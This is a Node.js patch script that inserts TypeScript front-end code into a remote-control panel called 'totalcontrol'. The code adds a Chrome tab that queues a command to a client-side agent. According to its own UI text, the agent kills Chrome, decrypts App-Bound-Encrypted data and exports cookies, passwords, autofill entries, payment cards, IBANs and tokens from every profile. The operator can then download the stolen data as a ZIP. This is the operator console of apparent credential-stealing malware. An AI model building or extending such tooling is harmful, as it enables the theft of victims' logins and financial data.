import fs from "fs";

const path = new URL("./src/client/totalcontrol.ts", import.meta.url);
let s = fs.readFileSync(path, "utf8");
const start = s.indexOf("function maskSecret(value: string): string {");
const end = s.indexOf("async function boot(): Promise<void> {");
if (start < 0 || end < 0) {
  console.error("markers not found", start, end);
  process.exit(1);
}

const replacement = `function renderChrome(): void {
  const panel = $("chrome-panel");
  if (!selectedId) {
    panel.innerHTML = \`<div class="empty">Select a client.</div>\`;
    return;
  }

  const snap = chromeSnapshot;
  const stats = snap?.stats;
  const updated = snap?.updatedAt ? new Date(snap.updatedAt).toLocaleString() : "—";
  const profiles = snap?.profiles ?? [];
  const n = (v: number | undefined) => (v == null ? 0 : v);

  const collectLabel = chromeLoading ? "Collecting…" : "Collect";
  const downloadDisabled = !snap || chromeDownloading || chromeLoading;
  const downloadLabel = chromeDownloading ? "Preparing ZIP…" : "Download ZIP";

  let body = "";
  if (!snap) {
    body = \`<div class="chrome-empty">
      <div class="chrome-empty__title">\${chromeLoading ? "Collecting Chrome data…" : "No snapshot yet"}</div>
      <p class="muted">\${
        chromeLoading
          ? "Agent is killing Chrome, decrypting ABE data and packing the export."
          : "Click Collect to gather cookies, passwords, autofill, cards and tokens from all profiles."
      }</p>
    </div>\`;
  } else {
    const pwdHint =
      n(stats?.passwordsV20) > 0
        ? \`<span class="muted"> · v20 locked: \${n(stats?.passwordsV20)}</span>\`
        : "";
    const err = snap.error ? \`<div class="term-err">\${esc(snap.error)}</div>\` : "";
    const profileChips = profiles.length
      ? profiles.map((p) => \`<span class="chrome-chip">\${esc(p)}</span>\`).join("")
      : \`<span class="muted">—</span>\`;
    const agentPath = snap.exportDir
      ? \`<div class="chrome-path"><span class="chrome-path__l">Agent folder</span><code>\${esc(snap.exportDir)}</code></div>\`
      : "";

    body = \`
      <section class="stats stats--5 chrome-stats">
        <div class="stat"><span class="stat__n">\${n(stats?.profiles) || profiles.length}</span><span class="stat__l">profiles</span></div>
        <div class="stat stat--green"><span class="stat__n">\${n(stats?.cookies)}</span><span class="stat__l">cookies</span></div>
        <div class="stat"><span class="stat__n">\${n(stats?.passwords)}</span><span class="stat__l">passwords</span></div>
        <div class="stat stat--amber"><span class="stat__n">\${n(stats?.autofill)}</span><span class="stat__l">autofill</span></div>
        <div class="stat"><span class="stat__n">\${n(stats?.cards) + n(stats?.ibans)}</span><span class="stat__l">cards / iban</span></div>
      </section>
      <section class="stats stats--3 chrome-stats chrome-stats--sub">
        <div class="stat"><span class="stat__n">\${n(stats?.passwordsDecrypted)}</span><span class="stat__l">passwords decrypted</span></div>
        <div class="stat"><span class="stat__n">\${n(stats?.tokens)}</span><span class="stat__l">tokens</span></div>
        <div class="stat"><span class="stat__n">\${n(stats?.passwordsV20)}</span><span class="stat__l">v20 locked</span></div>
      </section>
      <div class="chrome-profiles">
        <span class="chrome-profiles__l">Profiles</span>
        <div class="chrome-profiles__list">\${profileChips}</div>
      </div>
      \${err}
      <div class="chrome-pack box">
        <div class="chrome-pack__head">
          <div>
            <div class="chrome-pack__title">Export ready</div>
            <p class="muted chrome-pack__meta">JSON + Netscape cookies · all profiles · ZIP archive\${pwdHint}</p>
          </div>
          <button type="button" class="btn btn--run" id="chrome-download" \${downloadDisabled ? "disabled" : ""}>\${downloadLabel}</button>
        </div>
        <div class="chrome-pack__files">
          <span>cookies.json</span><span>cookies.txt</span><span>passwords.json</span>
          <span>autofill.json</span><span>cards.json</span><span>iban.json</span><span>tokens.json</span>
          <span>summary.json</span>
        </div>
        \${agentPath}
      </div>
    \`;
  }

  panel.innerHTML = \`<div class="chrome-panel">
    <div class="tc-tasks__bar chrome-bar">
      <button type="button" class="btn btn--run btn--sm" id="chrome-collect" \${chromeLoading ? "disabled" : ""}>\${collectLabel}</button>
      <span class="tc-tasks__meta">Updated: \${esc(updated)}</span>
    </div>
    \${body}
  </div>\`;

  $("chrome-collect")?.addEventListener("click", () => void collectChrome());
  $("chrome-download")?.addEventListener("click", () => void downloadChromeZip());
}

async function loadChromeSnapshot(clientId: string, rerender: boolean): Promise<void> {
  try {
    const res = await fetch(\`\${API}/clients/\${encodeURIComponent(clientId)}/chrome-setup\`, {
      cache: "no-store",
    });
    if (res.status === 401) {
      location.reload();
      return;
    }
    if (!res.ok) return;
    const data = (await res.json()) as { snapshot: ChromeSnapshot | null };
    if (data.snapshot && data.snapshot.updatedAt >= chromeLastUpdatedAt) {
      chromeSnapshot = data.snapshot;
      chromeLastUpdatedAt = data.snapshot.updatedAt;
      if (activeTab === "chrome" && rerender) renderChrome();
    }
  } catch {
    /* ignore */
  }
}

async function collectChrome(): Promise<void> {
  if (!selectedId || chromeLoading) return;
  chromeLoading = true;
  if (activeTab === "chrome") renderChrome();
  try {
    const res = await fetch(\`\${API}/clients/\${encodeURIComponent(selectedId)}/chrome-setup/collect\`, {
      method: "POST",
    });
    const data = (await res.json()) as { ok: boolean; command?: { id: string }; error?: string };
    if (!data.ok) throw new Error(data.error || \`Server \${res.status}\`);
    chromePendingCollect = data.command?.id ?? null;
    toast("Chrome collect queued", "info");
  } catch (err) {
    toast("Collect failed", "error", (err as Error).message);
    chromeLoading = false;
    if (activeTab === "chrome") renderChrome();
  }
}

async function downloadChromeZip(): Promise<void> {
  if (!selectedId || !chromeSnapshot || chromeDownloading) return;
  chromeDownloading = true;
  renderChrome();
  try {
    const res = await fetch(
      \`\${API}/clients/\${encodeURIComponent(selectedId)}/chrome-setup/download\`,
      { cache: "no-store" }
    );
    if (res.status === 401) {
      location.reload();
      return;
    }
    if (!res.ok) {
      let msg = \`Server \${res.status}\`;
      try {
        const j = (await res.json()) as { error?: string };
        if (j.error) msg = j.error;
      } catch {
        /* ignore */
      }
      throw new Error(msg);
    }
    const blob = await res.blob();
    const cd = res.headers.get("Content-Disposition") || "";
    const m = /filename="?([^";]+)"?/i.exec(cd);
    const name = m?.[1] || \`chrome-\${selectedId}.zip\`;
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = name;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
    toast("ZIP downloaded", "success", name);
  } catch (err) {
    toast("Download failed", "error", (err as Error).message);
  } finally {
    chromeDownloading = false;
    if (activeTab === "chrome") renderChrome();
  }
}

async function pollChromeCommands(): Promise<void> {
  if (!selectedId || activeTab !== "chrome") return;
  try {
    const res = await fetch(\`\${API}/clients/\${encodeURIComponent(selectedId)}/commands\`);
    if (!res.ok) return;
    const data = (await res.json()) as { commands: TcCommand[] };
    if (chromePendingCollect) {
      const hit = (data.commands ?? []).find((c) => c.id === chromePendingCollect);
      if (hit && (hit.status === "done" || hit.status === "failed")) {
        toast(hit.result || hit.status, hit.status === "done" ? "success" : "error");
        chromePendingCollect = null;
        chromeLoading = false;
        await loadChromeSnapshot(selectedId, true);
      }
    }
  } catch {
    /* ignore */
  }
}

`;

s = s.slice(0, start) + replacement + s.slice(end);
fs.writeFileSync(path, s);
console.log("OK replaced", end - start, "->", replacement.length);
